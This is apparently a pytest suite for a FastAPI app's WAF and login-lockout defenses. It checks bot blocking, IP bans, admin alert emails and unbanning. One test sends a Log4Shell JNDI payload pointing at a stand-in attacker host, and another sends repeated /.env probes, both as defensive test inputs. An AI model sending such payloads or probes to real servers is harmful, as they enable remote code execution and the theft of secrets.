from unittest.mock import patch
import pytest
from fastapi.testclient import TestClient

from backend.main import app
from backend.middleware.edge_waf import reset_waf_state, is_ip_waf_banned, get_waf_status
from backend.routes.auth import unblock_login_ip, create_access_token
from backend.security import ALERT_COOLDOWN, get_security_alert_recipients

client = TestClient(app)


@pytest.fixture(autouse=True)
def _clean_security_state(monkeypatch):
    reset_waf_state()
    ALERT_COOLDOWN.clear()
    unblock_login_ip("198.51.100.200")
    unblock_login_ip("203.0.113.88")
    yield
    reset_waf_state()
    ALERT_COOLDOWN.clear()
    unblock_login_ip("198.51.100.200")
    unblock_login_ip("203.0.113.88")


def test_blocks_unwanted_scraper_and_ai_bots_plus_log4shell():
    bot_uas = [
        "Mozilla/5.0 (compatible; Bytespider; https://zhanzhang.toutiao.com/)",
        "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.0",
        "CCBot/2.0 (https://commoncrawl.org/faq/)",
        "ClaudeBot/1.0; +claudebot@anthropic.com",
        "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)",
        "Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)",
        "Scrapy/2.11.0 (+https://scrapy.org)",
    ]
    for idx, bot_ua in enumerate(bot_uas):
        r = client.get("/health", headers={"User-Agent": bot_ua, "X-Real-IP": f"198.51.100.{20 + idx}"})
        assert r.status_code == 403, f"Expected 403 for unwanted bot {bot_ua}, got {r.status_code}"

    r_jndi = client.get(
        "/health",
        headers={"User-Agent": "${jndi:ldap://evil.example/a}", "X-Real-IP": "198.51.100.40"},
    )
    assert r_jndi.status_code == 403

    status = get_waf_status()
    assert status["stats"]["bots_blocked"] >= 7
    assert status["stats"]["total_blocked"] >= 8


def test_5_failed_logins_locks_ip_and_emails_real_admin_and_allows_unban(monkeypatch):
    monkeypatch.setenv("ENABLE_TEST_IP_LOCKOUT", "1")
    monkeypatch.setenv("ADMIN_EMAIL", "nanthishvaran17@gmail.com")
    monkeypatch.delenv("ALERT_EMAIL_RECIPIENT", raising=False)

    assert "nanthishvaran17@gmail.com" in get_security_alert_recipients()
    assert "admin@nandha.edu.in" not in get_security_alert_recipients()

    sent_emails = []

    def fake_send_email(recipient, subject, html_body, attachments=None, text_body=None):
        sent_emails.append((recipient, subject, html_body))
        return True, "MOCK_OK"

    friend_ip = "198.51.100.200"
    headers = {
        "Origin": "https://nandha-leetcode.duckdns.org",
        "Referer": "https://nandha-leetcode.duckdns.org/",
        "User-Agent": "Mozilla/5.0 Chrome/131.0",
        "X-Real-IP": friend_ip,
    }

    with patch("backend.services.email_service.send_email", side_effect=fake_send_email):
        for attempt in range(1, 5):
            r = client.post(
                "/api/auth/login",
                json={"username": "wronguser@nandha.edu", "password": "BadPassword!123"},
                headers=headers,
            )
            assert r.status_code == 401, f"Attempt {attempt} returned {r.status_code}"

        # 5th failed attempt triggers IP lockout (429) AND sends admin alert email
        r5 = client.post(
            "/api/auth/login",
            json={"username": "wronguser@nandha.edu", "password": "BadPassword!123"},
            headers=headers,
        )
        assert r5.status_code == 429

        # 6th attempt stays locked out even before hitting credential check
        r6 = client.post(
            "/api/auth/login",
            json={"username": "wronguser@nandha.edu", "password": "BadPassword!123"},
            headers=headers,
        )
        assert r6.status_code == 429

    assert len(sent_emails) == 1, f"Expected 1 consolidated admin alert email, got {len(sent_emails)}"
    rcpt, subj, body = sent_emails[0]
    assert rcpt == "nanthishvaran17@gmail.com"
    assert "SECURITY ALERT" in subj.upper()
    assert friend_ip in body
    assert "5 attempts" in body

    # Unauthenticated access to firewall status must be blocked
    assert client.get("/api/system/firewall/status").status_code in (401, 403)

    # Admin can inspect active lockout and unban friend's IP cleanly
    admin_tok = create_access_token({"sub": "admin", "role": "Super Admin", "email": "nanthishvaran17@gmail.com"})
    admin_hdrs = {
        "Authorization": f"Bearer {admin_tok}",
        "Origin": "https://nandha-leetcode.duckdns.org",
    }
    fw_res = client.get("/api/system/firewall/status", headers=admin_hdrs)
    assert fw_res.status_code == 200
    fw_data = fw_res.json()
    assert any(item["ip"] == friend_ip for item in fw_data["active_login_lockouts"])

    unban_res = client.post("/api/system/firewall/unban", json={"ip": friend_ip}, headers=admin_hdrs)
    assert unban_res.status_code == 200
    assert unban_res.json()["login_lockout_cleared"] is True

    # After admin unban, next request reaches normal auth (401 invalid creds, not 429 lockout)
    r_after = client.post(
        "/api/auth/login",
        json={"username": "wronguser@nandha.edu", "password": "BadPassword!123"},
        headers=headers,
    )
    assert r_after.status_code == 401


def test_waf_auto_ban_sends_admin_email_and_admin_can_unban(monkeypatch):
    monkeypatch.setenv("ADMIN_EMAIL", "nanthishvaran17@gmail.com")
    attacker_ip = "203.0.113.88"
    sent_emails = []

    def fake_send_email(recipient, subject, html_body, attachments=None, text_body=None):
        sent_emails.append((recipient, subject, html_body))
        return True, "MOCK_OK"

    with patch("backend.services.email_service.send_email", side_effect=fake_send_email):
        for _ in range(5):
            r = client.get("/.env", headers={"X-Forwarded-For": attacker_ip})
            assert r.status_code == 403

    assert is_ip_waf_banned(attacker_ip) is True
    assert len(sent_emails) == 1
    assert sent_emails[0][0] == "nanthishvaran17@gmail.com"
    assert attacker_ip in sent_emails[0][2]

    admin_tok = create_access_token({"sub": "admin", "role": "Super Admin", "email": "nanthishvaran17@gmail.com"})
    admin_hdrs = {"Authorization": f"Bearer {admin_tok}", "Origin": "https://nandha-leetcode.duckdns.org"}
    client.post("/api/system/firewall/unban", json={"ip": attacker_ip}, headers=admin_hdrs)
    assert is_ip_waf_banned(attacker_ip) is False
